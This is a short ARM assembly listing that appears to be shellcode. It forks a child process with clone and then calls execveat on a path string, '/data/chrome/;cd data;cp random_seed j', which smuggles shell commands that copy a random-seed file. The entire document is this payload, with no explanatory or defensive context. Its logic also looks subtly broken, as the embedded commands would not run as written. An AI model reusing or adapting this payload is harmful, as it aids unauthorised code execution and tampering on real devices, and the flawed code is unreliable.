.arm
.syntax unified
.global _start
_start:
    push {r4-r11,lr}
    sub sp, sp, #8
    sub r1, sp, #0x100
    mov r0, #0x111
    mov r2, #0
    mov r3, #0
    mov r4, #0
    mov r7, #120
    svc #0
    cmp r0, #0
    beq child
    add sp, sp, #8
    pop {r4-r11,pc}
child:
    adr r1, path
    str r1, [sp]
    adr r2, cstr
    str r2, [sp,#4]
    mov r2, #0
    str r2, [sp,#8]
    mvn r0, #0x63
    mov r2, sp
    mov r3, #0
    mov r4, #0
    movw r7, #0x183
    svc #0
    mov r0, #0
    mov r7, #1
    svc #0
    b .
.balign 4
path:
    .asciz "/data/chrome/;cd data;cp random_seed j"
cstr:
    .asciz "c"
